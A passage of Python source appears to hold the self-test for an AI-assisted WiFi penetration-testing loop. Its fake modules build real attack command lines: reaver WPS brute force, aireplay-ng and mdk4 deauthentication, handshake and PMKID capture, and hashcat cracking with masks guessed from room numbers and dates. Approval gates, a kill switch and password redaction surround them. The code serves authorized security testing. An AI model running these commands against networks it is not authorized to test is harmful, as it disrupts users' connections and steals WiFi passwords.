                        "reason": str(exc)}
            self._set_step(self.state.get("step", ""), "已拒绝")
            self._append_log("run_refused", reason=str(exc),
                             mode=self._mode_str())
            raise

    def status(self) -> dict:
        """只读状态（界面轮询用）：步骤、方法、尝试、停止标志。"""
        return {"run_id": self._run_id, "step": self.state.get("step", ""),
                "status": self.state.get("status", ""),
                "serial": self.state.get("serial", ""),
                "mode": self._mode_str(),
                "target": self.state.get("target"),
                "approved": bool(self.state.get("approved")),
                "method": self.state.get("method", ""),
                "attempts": list(self.state.get("attempts", [])),
                "deauth_backend": self._deauth_backend,
                "privilege": self._privilege_mode,
                "pmkid": self.state.get("pmkid_result"),
                "stop_requested": self._stop.is_set(),
                "log_seq": len(self.log_records())}


def _redact_chain_line(line: str, chains) -> str:
    """链输出红线：reaver 的 PIN/PSK + hashcat 破解行的口令部分。

    reaver 行走 chains.redact_reaver_line；hashcat 破解行
    `WPA*02*<hash>:<password>` 的口令段也打码——证据文件是
    落盘的，PSK 绝不能进。"""
    line = chains.redact_reaver_line(line)
    line = re.sub(r"(WPA\*\d{2}\*[^:]*:).+$", r"\1***", line)
    return line


def cmd_selftest() -> int:
    """自检：假 Kill Switch / 假 WiFi 校验 / 假 AI / 假链模块。

    假链只记命令、不发包、不起真子进程；假 AI 不调 Ollama。
    真机执行不在此列（见文件头“未覆盖”）。"""
    import shutil
    import tempfile

    passed = 0
    failed = 0

    def check(name: str, cond: bool, detail: str = "") -> None:
        nonlocal passed, failed
        print(f"{'PASS' if cond else 'FAIL'}  {name}  {detail}")
        if cond:
            passed += 1
        else:
            failed += 1

    def write_fake_modules(base: Path) -> None:
        """假 p0_kill_switch / wifi_integration / ai_calling（读控制文件）。"""
        (base / "p0_kill_switch.py").write_text(
            "import json, os\n"
            "from pathlib import Path\n"
            "class KillSwitch:\n"
            "    def __init__(self, d=None):\n"
            "        self.dir = Path(d) if d else Path('.')\n"
            "    def _ctl(self):\n"
            "        p = Path(os.environ.get('FAKE_CONTROL', ''))\n"
            "        return json.loads(p.read_text()) if p.exists() else {}\n"
            "    def is_locked(self):\n"
            "        return bool(self._ctl().get('locked'))\n"
            "    def require_not_locked(self):\n"
            "        if self.is_locked():\n"
            "            raise Exception('Kill Switch 已锁定')\n",
            encoding="utf-8")
        (base / "wifi_integration.py").write_text(
            "import json, os\n"
            "from pathlib import Path\n"
            "class WifiIntegration:\n"
            "    def __init__(self, d=None, platform_dir=None, module_dirs=()):\n"
            "        self.dir = Path(d) if d else Path('.')\n"
            "        self._s = None; self._snap = None\n"
            "    def set_session_approved(self, s, a=''):\n"
            "        self._s = s; return {'serial': s}\n"
            "    def set_exam_mode(self, a=''):\n"
            "        self._s = 'exam-mode'; return {'serial': 'exam-mode'}\n"
            "    def lock_target(self, bssid, ssid='', channel=None):\n"
            "        if not self._s:\n"
            "            raise Exception('未登记会话')\n"
            "        if self._snap is not None:\n"
            "            raise Exception('快照已锁定')\n"
            "        self._snap = {'snapshot_hash': 'a' * 64,\n"
            "                      'targets': [{'bssid': bssid, 'ssid': ssid,\n"
            "                                  'channel': channel}],\n"
            "                      'serial': self._s}\n"
            "        return self._snap\n"
            "    def reset_snapshot(self, reason=''):\n"
            "        old = self._snap\n"
            "        self._snap = None\n"
            "        return {'reset': True,\n"
            "                'old_snapshot_hash': (old or {}).get('snapshot_hash', '')}\n"
            "    def check_chain(self, action, bssid=None):\n"
            "        if not self._s:\n"
            "            return False, '未登记会话'\n"
            "        if self._snap is None:\n"
            "            return False, '目标未锁定'\n"
            "        if action not in ('scan', 'wps', 'handshake',\n"
            "                          'hashcat', 'pmkid', 'report'):\n"
            "            return False, '未知动作：不在允许列表内'\n"
            "        if bssid != self._snap['targets'][0]['bssid']:\n"
            "            return False, '目标不在锁定快照内'\n"
            "        return True, '批准会话有效，目标在锁定快照内。'\n",
            encoding="utf-8")
        (base / "ai_calling.py").write_text(
            "import json, os\n"
            "from pathlib import Path\n"
            "def _ctl():\n"
            "    p = Path(os.environ.get('FAKE_CONTROL', ''))\n"
            "    return json.loads(p.read_text()) if p.exists() else {}\n"
            "class AICalling:\n"
            "    def __init__(self, d=None, module_dirs=()):\n"
            "        self.dir = Path(d) if d else Path('.')\n"
            "    def set_session_approved(self, s, a=''):\n"
            "        return {'serial': s}\n"
            "    def diagnose(self, state=None):\n"
            "        c = _ctl()\n"
            "        if c.get('diagnose') == 'fallback':\n"
            "            return {'ok': True, 'source': 'fallback',\n"
            "                    'text': '诊断：规则兜底，已发现 1 个 AP。\\n'\n"
            "                    '下一步：锁定目标后选方法。\\nPTES 阶段：威胁建模',\n"
            "                    'note': '模型不可用，这是规则兜底。'}\n"
            "        return {'ok': True, 'source': 'model',\n"
            "                'text': '诊断：已发现 1 个 AP。\\n下一步：锁定目标。'\n"
            "                '\\nPTES 阶段：威胁建模'}\n"
            "    def select_method(self, target, room='', date_hint=''):\n"
            "        c = _ctl()\n"
            "        m = c.get('method', 'wps')\n"
            "        if m == 'down':\n"
            "            return {'ok': False, 'source': 'unavailable',\n"
            "                    'kb_hits': [], 'method': None, 'reason': '',\n"
            "                    'text': '', 'note': '模型不可用，方法没选。'}\n"
            "        return {'ok': True, 'source': 'model',\n"
            "                'kb_hits': [{'kb': 'PTES', 'kind': 'doc',\n"
            "                            'ref': 'PTES-2-WIFI-001',\n"
            "                            'title': 'WiFi 侦察', 'snippet': 'WPS'}],\n"
            "                'method': m, 'reason': '模型选了 ' + m,\n"
            "                'text': '模型选了 ' + m}\n"
            "    def draft_report_section(self, findings):\n"
            "        usable = [f for f in findings\n"
            "                  if f.get('status') == '已确认']\n"
            "        if not usable:\n"
            "            return {'ok': False, 'source': 'none', 'text': '',\n"
            "                    'usable': [], 'excluded': [],\n"
            "                    'note': '没有能进报告的已确认发现，草稿没写。'}\n"
            "        return {'ok': True, 'source': 'model',\n"
            "                'text': '## 逐条发现\\n' + usable[0]['title'] + '\\n'\n"
            "                '以上均须人工复核后才能进正式报告。',\n"
            "                'usable': usable, 'excluded': []}\n",
            encoding="utf-8")

    def write_fake_privilege(base: Path) -> None:
        """假 privilege 模块：wrap_command 只拼 pkexec 形式，
        不真调 pkexec（本机 VM 没有 pkexec/策略）。"""
        (base / "privilege.py").write_text(
            "import os\n"
            "def wrap_command(cmd, available=None):\n"
            "    tool = os.path.basename(cmd[0])\n"
            "    if tool not in ('iw', 'ip', 'airodump-ng', 'aireplay-ng',\n"
            "                    'hcxdumptool', 'hcxpcapngtool', 'mdk4',\n"
            "                    'reaver'):\n"
            "        raise ValueError('不在特权白名单：' + tool)\n"
            "    if available is False:\n"
            "        return None\n"
            "    return ['pkexec', '--action', 'com.apny.aitools.' + tool,\n"
            "            '/usr/sbin/' + tool] + list(cmd[1:])\n"
            "def polkit_available():\n"
            "    return True\n"
            "def status():\n"
            "    return {'running_as_root': False, 'pkexec': True,\n"
            "            'policy_installed': True, 'mode': 'polkit',\n"
            "            'tools': {}}\n",
            encoding="utf-8")

    def write_fake_viz(base: Path) -> Path:
        """假平台副本：vizcrack/chains.py + nic.py（只记命令，不发包）。"""
        viz = base / "vizcrack"
        viz.mkdir(parents=True, exist_ok=True)
        (viz / "__init__.py").write_text("", encoding="utf-8")
        (viz / "chains.py").write_text(
            "import json, os, re, time\n"
            "from pathlib import Path\n"
            "WORDLIST = os.path.expanduser('~/sage.policy.txt')\n"
            "MONITOR_IFACE = 'wlan1mon'\n"
            "PMKID_IFACE = 'wlan1'\n"
            "def _ctl():\n"
            "    p = Path(os.environ.get('FAKE_CONTROL', ''))\n"
            "    return json.loads(p.read_text()) if p.exists() else {}\n"
            "def _calls():\n"
            "    p = Path(os.environ.get('FAKE_CALLS', ''))\n"
            "    return p\n"
            "class ChainRunner:\n"
            "    def __init__(self, log_cb=None, progress_cb=None):\n"
            "        self.log_cb = log_cb or (lambda line: None)\n"
            "        self._stopped = False\n"
            "        self.proc = None\n"
            "    def run(self, cmd, timeout_s, parser=None):\n"
            "        c = _ctl()\n"
            "        cp = _calls()\n"
            "        if cp:\n"
            "            with open(cp, 'a', encoding='utf-8') as fh:\n"
            "                fh.write(json.dumps(cmd, ensure_ascii=False) + '\\n')\n"
            "        prog = cmd[0] if cmd else ''\n"
            "        if prog == 'reaver':\n"
            "            if c.get('slow_wps'):\n"
            "                for _ in range(100):\n"
            "                    if self._stopped:\n"
            "                        return {'rc': None, 'timed_out': True,\n"
            "                                'parsed': {}}\n"
            "                    time.sleep(0.05)\n"
            "            mode = c.get('wps', 'fail')\n"
            "            if mode == 'cracked':\n"
            "                self.log_cb(\"WPS PIN: '12345678'\")\n"
            "                self.log_cb(\"WPA PSK: 'hunter2'\")\n"
            "                return {'rc': 0, 'timed_out': False,\n"
            "                        'parsed': {'pin': '12345678',\n"
            "                                   'psk': 'hunter2'}}\n"
            "            if mode == 'locked':\n"
            "                return {'rc': 0, 'timed_out': False,\n"
            "                        'parsed': {'locked_hint': True}}\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        if prog == 'airodump-ng':\n"
            "            if '--write' in cmd:\n"
            "                prefix = cmd[cmd.index('--write') + 1]\n"
            "                Path(prefix + '-01.cap').write_text('fake cap',\n"
            "                                                   encoding='utf-8')\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        if prog == 'aireplay-ng':\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        if prog == 'hcxpcapngtool':\n"
            "            out = cmd[cmd.index('-o') + 1]\n"
            "            Path(out).write_text('WPA*02*aaaa:bbbb\\n',\n"
            "                                 encoding='utf-8')\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        if prog == 'hcxdumptool':\n"
            "            if '-w' in cmd:\n"
            "                Path(cmd[cmd.index('-w') + 1]).write_text(\n"
            "                    'fake pcapng', encoding='utf-8')\n"
            "            elif '-o' in cmd:\n"
            "                Path(cmd[cmd.index('-o') + 1]).write_text(\n"
            "                    'fake pcapng', encoding='utf-8')\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        if prog == 'hashcat':\n"
            "            if '--show' in cmd:\n"
            "                return {'rc': 0, 'timed_out': False,\n"
            "                        'parsed': {'psk': 'hunter2'}}\n"
            "            mode = c.get('hashcat', 'fail')\n"
            "            if mode == 'cracked':\n"
            "                self.log_cb('WPA*02*aaaa:bbbb:hunter2')\n"
            "                return {'rc': 0, 'timed_out': False,\n"
            "                        'parsed': {'recovered': (1, 1),\n"
            "                                   'psk': 'hunter2'}}\n"
            "            if mode == 'exhausted':\n"
            "                return {'rc': 0, 'timed_out': False,\n"
            "                        'parsed': {'exhausted': True}}\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "    def stop(self):\n"
            "        self._stopped = True\n"
            "def wps_command(bssid, channel, iface='wlan1mon'):\n"
            "    return ['reaver', '-i', iface, '-b', bssid, '-c',\n"
            "            str(channel), '-K', '1', '-vv']\n"
            "def handshake_capture_command(channel, prefix, iface='wlan1mon'):\n"
            "    return ['airodump-ng', '--channel', str(channel),\n"
            "            '--ignore-negative-one', '--write', prefix,\n"
            "            '--output-format', 'pcap,csv', iface]\n"
            "def deauth_command(bssid, iface='wlan1mon'):\n"
            "    return ['aireplay-ng', '--deauth', '5', '-a', bssid,\n"
            "            '--ignore-negative-one', iface]\n"
            "def deauth_station_command(bssid, station_mac,\n"
            "                           iface='wlan1mon'):\n"
            "    return ['aireplay-ng', '--deauth', '5', '-a', bssid,\n"
            "            '-c', station_mac.upper(),\n"
            "            '--ignore-negative-one', iface]\n"
            "def mdk4_deauth_command(bssid, channel, stations=None,\n"
            "                        clients_file=None,\n"
            "                        iface='wlan1mon'):\n"
            "    cmd = ['mdk4', iface, 'd', '-B', bssid, '-c',\n"
            "           str(channel)]\n"
            "    sts = [s.upper() for s in (stations or []) if s]\n"
            "    if len(sts) == 1:\n"
            "        cmd += ['-S', sts[0]]\n"
            "    elif len(sts) > 1:\n"
            "        if not clients_file:\n"
            "            raise ValueError('mdk4 多设备 deauth 需要先写 clients 文件')\n"
            "        cmd += ['-b', clients_file]\n"
            "    return cmd\n"
            "def write_deauth_clients_file(stations, path):\n"
            "    macs = [s.strip().upper() for s in stations\n"
            "            if s and s.strip()]\n"
            "    if not macs:\n"
            "        raise ValueError('写 deauth 客户端文件需要至少一个 MAC')\n"
            "    Path(path).write_text('\\n'.join(macs) + '\\n',\n"
            "                          encoding='utf-8')\n"
            "    return path\n"
            "def deauth_backend_available(backend):\n"
            "    if backend not in ('aireplay-ng', 'mdk4'):\n"
            "        return False, '未知 deauth 后端：' + backend\n"
            "    if backend == 'mdk4' and _ctl().get('no_mdk4'):\n"
            "        return False, 'mdk4 未装'\n"
            "    return True, backend + ' 可用'\n"
            "def resolve_deauth_backend(requested):\n"
            "    req = (requested or 'aireplay-ng').strip()\n"
            "    if req not in ('aireplay-ng', 'mdk4', 'auto'):\n"
            "        raise ValueError('未知 deauth 后端：' + requested)\n"
            "    if req == 'auto':\n"
            "        if deauth_backend_available('mdk4')[0]:\n"
            "            return 'mdk4', '自动选了 mdk4（在场）'\n"
            "        return 'aireplay-ng', '自动选了 aireplay-ng（mdk4 未装）'\n"
            "    if req == 'mdk4' and not deauth_backend_available('mdk4')[0]:\n"
            "        return 'aireplay-ng', 'mdk4 未装，已回落 aireplay-ng'\n"
            "    return req, req + ' 可用'\n"
            "def deauth_commands(backend, bssid, channel, stations=None,\n"
            "                    clients_file=None, iface='wlan1mon'):\n"
            "    if backend == 'mdk4':\n"
            "        return [mdk4_deauth_command(bssid, channel, stations,\n"
            "                                    clients_file, iface)]\n"
            "    sts = [s.upper() for s in (stations or []) if s]\n"
            "    if not sts:\n"
            "        return [deauth_command(bssid, iface)]\n"
            "    return [deauth_station_command(bssid, m, iface)\n"
            "            for m in sts]\n"
            "def hcxpcapngtool_convert_command(inp, out):\n"
            "    return ['hcxpcapngtool', '-o', out, inp]\n"
            "def hashcat_command(h, wordlist=WORDLIST):\n"
            "    return ['hashcat', '-m', '22000', h, wordlist, '-w', '3']\n"
            "def hashcat_show_command(h):\n"
            "    return ['hashcat', '-m', '22000', h, '--show']\n"
            "def pmkid_capture_command(channel, prefix, iface='wlan1'):\n"
            "    return ['hcxdumptool', '-i', iface, '-c', str(channel),\n"
            "            '--rds=1', '-w', prefix + '.pcapng']\n"
            "def pmkid_convert_command(p, h):\n"
            "    return ['hcxpcapngtool', '-o', h, p]\n"
            "def pmkid_tools_present():\n"
            "    return (False, '缺 hcxdumptool') if _ctl().get('no_pmkid_tools') \\\n"
            "        else (True, 'ok')\n"
            "def validate_handshake_file(path):\n"
            "    try:\n"
            "        txt = Path(path).read_text(encoding='utf-8',\n"
            "                                   errors='replace')\n"
            "    except OSError:\n"
            "        return {'checked': False, 'has_handshake': None,\n"
            "                'tool': 'none', 'reason': '文件不存在'}\n"
            "    if 'WPA*' in txt:\n"
            "        return {'checked': True, 'has_handshake': True,\n"
            "                'tool': 'hc22000', 'reason': '含有效 WPA* 行'}\n"
            "    return {'checked': True, 'has_handshake': False,\n"
            "            'tool': 'hc22000', 'reason': '无有效 WPA* 行'}\n"
            "def parse_reaver_line(line):\n"
            "    return {}\n"
            "def parse_hashcat_line(line):\n"
            "    return {}\n"
            "def redact_reaver_line(line):\n"
            "    line = re.sub(r'(Trying pin\\s*\")[^\"]*(\")', r'\\1********\\2', line)\n"
            "    line = re.sub(r\"(WPS PIN:\\s*')[^']*(')\", r'\\1********\\2', line)\n"
            "    line = re.sub(r\"(WPA PSK:\\s*')[^']*(')\", r'\\1********\\2', line)\n"
            "    return line\n",
            encoding="utf-8")
        (viz / "nic.py").write_text(
            "import json, os\n"
            "from pathlib import Path\n"
            "def _ctl():\n"
            "    p = Path(os.environ.get('FAKE_CONTROL', ''))\n"
            "    return json.loads(p.read_text()) if p.exists() else {}\n"
            "def switch_channel(channel, monitor_iface='wlan1mon',\n"
            "                   attack_iface='wlan1'):\n"
            "    if _ctl().get('switch_channel') is False:\n"
            "        return False, '换信道失败：假验证不过'\n"
            "    return True, '假：信道已切'\n"
            "def wlan1mon_ready(monitor_iface='wlan1mon'):\n"
            "    return True, 'monitor 且 UP'\n",
            encoding="utf-8")
        return base

    _loop_counter = [0]

    def new_loop(td: Path, control: dict, *, dry_run: bool = False,
                 rules_enabled: bool = False,
                 rockyou_path: str | None = None,
                 best64_path: str | None = None,
                 deauth_backend: str = "aireplay-ng",
                 privilege: str = "root") -> WifiAutoLoop:
        """一轮自检用的全新循环：假模块 + 假平台 + 控制文件。
        本机 VM 没有 hcxpcapngtool / hashcat / rockyou / best64，
        所以在 PATH 上放一个假 hcxpcapngtool（exit 0，不产出文件，
        只验证工具存在性检查）；rules 的词表/规则文件经参数传
        入临时文件。"""
        _loop_counter[0] += 1
        data = td / f"platform-data-{_loop_counter[0]}"
        data.mkdir(parents=True, exist_ok=True)
        ctl = td / "fake_control.json"
        ctl.write_text(json.dumps(control, ensure_ascii=False),
                       encoding="utf-8")
        calls = td / "fake_calls.jsonl"
        if calls.exists():
            calls.unlink()
        os.environ["FAKE_CONTROL"] = str(ctl)
        os.environ["FAKE_CALLS"] = str(calls)
        fakebin = td / "fakebin"
        fakebin.mkdir(parents=True, exist_ok=True)
        (fakebin / "hcxpcapngtool").write_text(
            "#!/bin/sh\nexit 0\n", encoding="utf-8")
        os.chmod(fakebin / "hcxpcapngtool", 0o755)
        os.environ["PATH"] = str(fakebin) + os.pathsep + \
            os.environ.get("PATH", "")
        write_fake_modules(td)
        write_fake_privilege(td)
        vizdir = write_fake_viz(td)
        return WifiAutoLoop(data, platform_dir=vizdir,
                            module_dirs=(td,), dry_run=dry_run,
                            rules_enabled=rules_enabled,
                            rockyou_path=rockyou_path,
                            best64_path=best64_path,
                            deauth_backend=deauth_backend,
                            privilege=privilege)

    # 考试模式自检用的真实底账模块：exam_mode.py 经 goals 符号链接
    # （your_files/exam-mode -> goals/.../files/exam-mode）解析后
    # HERE 落在 goals 目录，set_mode 默认搜不到工作区的
    # platform-audit.py；显式把真实文件路径传给 audit_dirs。
    # 生产 Kali 上平铺目录自带该文件，不受影响。
    _AUDIT_REAL = HERE.parent / "shared-core-step5-audit-ledger" \
        / "platform-audit.py"
    AUDIT_DIRS = (_AUDIT_REAL,) if _AUDIT_REAL.exists() else ()

    def prep(loop: WifiAutoLoop, room: str = "",
             date_hint: str = "") -> None:
        loop.register("20261204-0001", "tester")
        loop.lock_target("60:CF:84:66:DE:1D", "asus3000", 6,
                         room=room, date_hint=date_hint)
        loop.approve("tester")

    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        # 1. 登记 / 锁定 / 批准的门。
        loop = new_loop(td, {})
        try:
            loop.lock_target("60:CF:84:66:DE:1D", "asus3000", 6)
            check("未登记先锁定被拒", False)
        except WifiAutoLoopError:
            check("未登记先锁定被拒", True)
        try:
            loop.approve("tester")
            check("未锁定先批准被拒", False)
        except WifiAutoLoopError:
            check("未锁定先批准被拒", True)
        try:
            loop.register("bad", "tester")
            check("序号格式不对登记被拒", False)
        except WifiAutoLoopError:
            check("序号格式不对登记被拒", True)
        try:
            loop.run()
            check("未批准先跑被拒", False)
        except WifiAutoLoopError:
            check("未批准先跑被拒", True)
        prep(loop)
        try:
            loop.lock_target("60:CF:84:66:DE:AA", "x", 6)
            check("快照已锁定后改目标被拒", False)
        except WifiAutoLoopError:
            check("快照已锁定后改目标被拒", True)
        check("登记 + 锁定 + 批准走通",
              loop.state["step"] == "approve"
              and loop.state["approved"]["bssid"] == "60:CF:84:66:DE:1D")
        # 2. 红灯动作在立项处就拒。
        for red in ("delete_data", "denial_of_service", "write_prod_db",
                    "persist_backdoor", "out_of_scope"):
            try:
                loop._gate_red(red)
                check(f"红灯拒绝：{red}", False)
            except WifiAutoLoopError:
                check(f"红灯拒绝：{red}", True)
        check("wps-pin 永不在尝试顺序里",
              "wps-pin" not in ATTEMPT_ORDER
              and "wps-pin" not in str(METHOD_START))
        # 3. 快照外目标动作校验被拒。
        loop2 = new_loop(td, {})
        prep(loop2)
        loop2.state["target"] = {"bssid": "60:CF:84:66:DE:99",
                                 "ssid": "other", "channel": 6}
        try:
            loop2._check_chain("wps")
            check("快照外目标动作校验被拒", False)
        except WifiAutoLoopError:
            check("快照外目标动作校验被拒", True)
        # 4. 急停锁定全拒。
        loop3 = new_loop(td, {"locked": True})
        loop3.register("20261204-0001", "tester")
        try:
            loop3.lock_target("60:CF:84:66:DE:1D", "asus3000", 6)
            check("急停锁定时锁定被拒", False)
        except WifiAutoLoopError:
            check("急停锁定时锁定被拒", True)
        # 5. 停止标志：跑之前停，不动任何链。
        loop4 = new_loop(td, {})
        prep(loop4)
        loop4.request_stop("tester")
        out = loop4.run()
        check("跑之前已停止，不跑任何尝试",
              out["status"] == "已停止" and loop4.state["attempts"] == [])
        # 6. 演练模式：只记不执行。
        loop5 = new_loop(td, {}, dry_run=True)
        prep(loop5)
        out = loop5.run()
        calls = (td / "fake_calls.jsonl").read_text(
            encoding="utf-8") if (td / "fake_calls.jsonl").exists() else ""
        check("演练模式不调任何链命令", calls.strip() == "")
        check("演练模式三条尝试都记 executed=False",
              len(out["attempts"]) == 3
              and all(a["executed"] is False for a in out["attempts"]))
        check("演练模式报告说没发现可写",
              out["report"]["ok"] is False)
        # 7. 模型不可用：选方法走固定顺序，不编方法。
        loop6 = new_loop(td, {"method": "down"})
        prep(loop6)
        res = loop6.select_method()
        check("模型不可用时选方法走固定顺序",
              res["order"] == list(ATTEMPT_ORDER))
        check("模型不可用时有兜底记录",
              any(r["event"] == "select_method_fallback"
                  for r in loop6.log_records()))
        # 8. AI 选 handshake：从握手开始，不先打 WPS。
        loop7 = new_loop(td, {"method": "handshake"})
        prep(loop7)
        res = loop7.select_method()
        check("AI 选 handshake 时从握手开始",
              res["order"] == ["handshake", "pmkid"])
        # 9. AI 选 scan / 未知方法：回落到固定顺序。
        loop8 = new_loop(td, {"method": "scan"})
        prep(loop8)
        check("AI 选 scan 时回落固定顺序",
              loop8.select_method()["order"] == list(ATTEMPT_ORDER))
        loop9 = new_loop(td, {"method": "nmap"})
        prep(loop9)
        check("AI 选未知方法时回落固定顺序",
              loop9.select_method()["order"] == list(ATTEMPT_ORDER))
        # 10. 诊断兜底来源标明。
        loop10 = new_loop(td, {"diagnose": "fallback"})
        prep(loop10)
        d = loop10.diagnose()
        check("诊断兜底来源标明 fallback", d["source"] == "fallback")
        # 11. 真链（假的）：WPS 破解就停，找得到证据，PIN/PSK 不进日志。
        loop11 = new_loop(td, {"wps": "cracked"})
        prep(loop11)
        out = loop11.run()
        check("WPS 破解后停下，不再试握手",
              out["cracked"] is True and len(out["attempts"]) == 1
              and out["attempts"][0]["method"] == "wps")
        check("破解后有已确认发现",
              len(loop11.state["findings"]) == 1
              and loop11.state["findings"][0]["status"] == "已确认")
        check("报告草稿写出来了",
              out["report"]["ok"] is True)
        log_text = loop11.log_path.read_text(encoding="utf-8")
        state_text = loop11.state_path.read_text(encoding="utf-8")
        ev_text = "".join(
            p.read_text(encoding="utf-8", errors="replace")
            for p in loop11.evidence_dir.glob("*.log"))
        check("PIN 不进日志/状态/证据",
              "12345678" not in log_text + state_text + ev_text)
        check("PSK 不进日志/状态/证据",
              "hunter2" not in log_text + state_text + ev_text)
        check("证据文件存在", bool(list(loop11.evidence_dir.glob("*.log"))))
        check("日志链完整", loop11.verify_log() is None)
        check("CVSS/CWE 标明待人工评定",
              loop11.state["findings"][0]["cvss"] == "待人工评定")
        # 12. WPS 失败 -> 握手 -> PMKID，失败不中断循环。
        loop12 = new_loop(td, {"wps": "fail", "hashcat": "fail",
                               "no_pmkid_tools": False})
        prep(loop12)
        out = loop12.run()
        check("三条方法都试过才停",
              [a["method"] for a in out["attempts"]]
              == ["wps", "handshake", "pmkid"]
              and out["cracked"] is False)
        check("全失败时报告说没发现可写",
              out["report"]["ok"] is False)
        # 13. 换信道失败：不盲跑，不调链。
        loop13 = new_loop(td, {"switch_channel": False})
        prep(loop13)
        out = loop13.run()
        calls = (td / "fake_calls.jsonl").read_text(
            encoding="utf-8") if (td / "fake_calls.jsonl").exists() else ""
        check("换信道失败就不调链",
              "reaver" not in calls and "airodump-ng" not in calls)
        check("换信道失败记在尝试里",
              any("换信道失败" in a["reason"]
                  for a in out["attempts"]))
        # 14. 跑中途停止：杀当前链，停在步骤之间。
        import threading as _th
        loop14 = new_loop(td, {"wps": "fail", "slow_wps": True})
        prep(loop14)
        result: dict = {}

        def _run():
            try:
                result["out"] = loop14.run()
            except WifiAutoLoopError as exc:
                result["err"] = str(exc)

        t = _th.Thread(target=_run, daemon=True)
        t.start()
        time.sleep(0.3)
        loop14.request_stop("tester")
        t.join(timeout=10)
        check("跑中途停止能停下",
              result.get("out", {}).get("status") == "已停止"
              or "err" in result)
        check("停止后不再试下一条",
              len(loop14.state["attempts"]) <= 1)
        # 15. 第二轮不 reset 拒绝；reset 后能重新登记。
        try:
            loop11.run()
            check("同一轮跑第二次被拒", False)
        except WifiAutoLoopError:
            check("同一轮跑第二次被拒", True)
        loop11.reset()
        loop11.register("20261204-0002", "tester")
        check("reset 后能重新登记",
              loop11.state["serial"] == "20261204-0002")
        check("全程日志链完整", loop11.verify_log() is None)
        # 16. hashcat 前腾显存：本机无 ollama/nvidia-smi 时不报错、
        # 不拒绝（best-effort，跳过检查）；显存不足时明确拒绝。
        loop16 = new_loop(td, {})
        prep(loop16)
        ok, note = loop16._free_gpu_for_hashcat()
        check("无模型服务/nvidia-smi 时腾显存不报错",
              isinstance(ok, bool) and isinstance(note, str))
        check("腾显存记进日志",
              any(r["event"] == "gpu_free"
                  for r in loop16.log_records()))
        _orig_run = subprocess.run

        def _fake_low(cmd, **kw):
            class _R:
                returncode = 0
                stdout = "417\n"
            return _R()

        subprocess.run = _fake_low
        try:
            ok, note = loop16._free_gpu_for_hashcat()
        finally:
            subprocess.run = _orig_run
        check("空闲显存不足时 hashcat 前拒绝",
              ok is False and "417" in note)
        check("显存不足也记进日志",
              any(r["event"] == "gpu_free"
                  and r.get("free_mib") == 417
                  for r in loop16.log_records()))
        # 17. PMKID 命令用 7.x 写法：--rds 不用 --enable_status，
        # -w 不用 -o（2026-12-01 真机：老写法直接被 7.1.2 拒了）。
        cmd = loop16._chains().pmkid_capture_command("6", "PREFIX")
        check("PMKID 命令用 --rds=1，不用 --enable_status",
              "--rds=1" in cmd
              and "--enable_status=1" not in cmd)
        check("PMKID 命令用 -w 写文件，不用 -o",
              "-w" in cmd and "-o" not in cmd)
        # 18. AI 选 room_mask：有门牌号时排最前，后面仍按快速通道。
        loop18 = new_loop(td, {"method": "room_mask"})
        prep(loop18, room="1401")
        res = loop18.select_method()
        check("有门牌号时 AI 选 room_mask 排最前",
              res["method"] == "room_mask"
              and res["order"][0] == "room_mask")
        check("有门牌号时快速通道含 room_mask、握手、PMKID",
              res["order"] == ["room_mask", "handshake", "pmkid"])
        # 19. room_mask 命令：含门牌号与正确掩码；4 位门牌号时
        # 3 位字母不跑（3+4=7 位，低于 WPA 8 位下限，hashcat 全拒
        # ——2026-12-01 真机验证）；6 位字母默认不跑（约 13 分钟）。
        loop19 = new_loop(td, {"wps": "fail", "hashcat": "fail"})
        prep(loop19, room="1401")
        out = loop19.run()
        calls19 = [json.loads(line) for line in
                   (td / "fake_calls.jsonl").read_text(
                       encoding="utf-8").splitlines() if line.strip()]
        room_cmds = [c for c in calls19
                     if c and c[0] == "hashcat"
                     and "1401" in " ".join(c)]
        check("room_mask 命令含门牌号与 4 位字母掩码",
              any(c == "?l?l?l?l1401" for cmd in room_cmds for c in cmd))
        check("room_mask 命令含 5 位字母掩码",
              any(c == "?l?l?l?l?l1401" for cmd in room_cmds for c in cmd))
        check("4 位门牌号时 3 位字母掩码不跑",
              not any(c == "?l?l?l1401" for cmd in room_cmds for c in cmd))
        check("6 位字母掩码默认不跑",
              not any(c == "?l?l?l?l?l?l1401"
                      for cmd in room_cmds for c in cmd))
        check("room_mask 失败后按顺序落到握手与 PMKID",
              [a["method"] for a in out["attempts"]]
              == ["wps", "room_mask", "handshake", "pmkid"])
        # 5 位门牌号时 3 位字母才跑（3+5=8 位，刚好够下限）。
        loop19b = new_loop(td, {"wps": "fail", "hashcat": "fail"})
        prep(loop19b, room="14015")
        loop19b.run()
        calls19b = [json.loads(line) for line in
                    (td / "fake_calls.jsonl").read_text(
                        encoding="utf-8").splitlines() if line.strip()]
        check("5 位门牌号时 3 位字母掩码跑",
              any(c == "?l?l?l14015" for cmd in calls19b for c in cmd))
        # 门牌号非数字、日期线索格式不对，锁定时就拒。
        loop19c = new_loop(td, {})
        loop19c.register("20261204-0001", "tester")
        try:
            loop19c.lock_target("60:CF:84:66:DE:1D", "asus3000", 6,
                                room="14A1")
            check("门牌号非数字锁定时被拒", False)
        except WifiAutoLoopError:
            check("门牌号非数字锁定时被拒", True)
        try:
            loop19c.lock_target("60:CF:84:66:DE:1D", "asus3000", 6,
                                date_hint="2000/2009")
            check("日期线索格式不对锁定时被拒", False)
        except WifiAutoLoopError:
            check("日期线索格式不对锁定时被拒", True)
        # 20. date_mask：AI 选它时排最前；用 -a 7 混合掩码 + 显式
        # 日期表，不用 ?d×6；日期表只含真实日期。
        loop20 = new_loop(td, {"method": "date_mask", "wps": "fail",
                               "hashcat": "fail"})
        prep(loop20, date_hint="2000-2009")
        res = loop20.select_method()
        check("有日期线索时 AI 选 date_mask 排最前",
              res["method"] == "date_mask"
              and res["order"][0] == "date_mask")
        out = loop20.run()
        calls20 = [json.loads(line) for line in
                   (td / "fake_calls.jsonl").read_text(
                       encoding="utf-8").splitlines() if line.strip()]
        date_cmds = [c for c in calls20
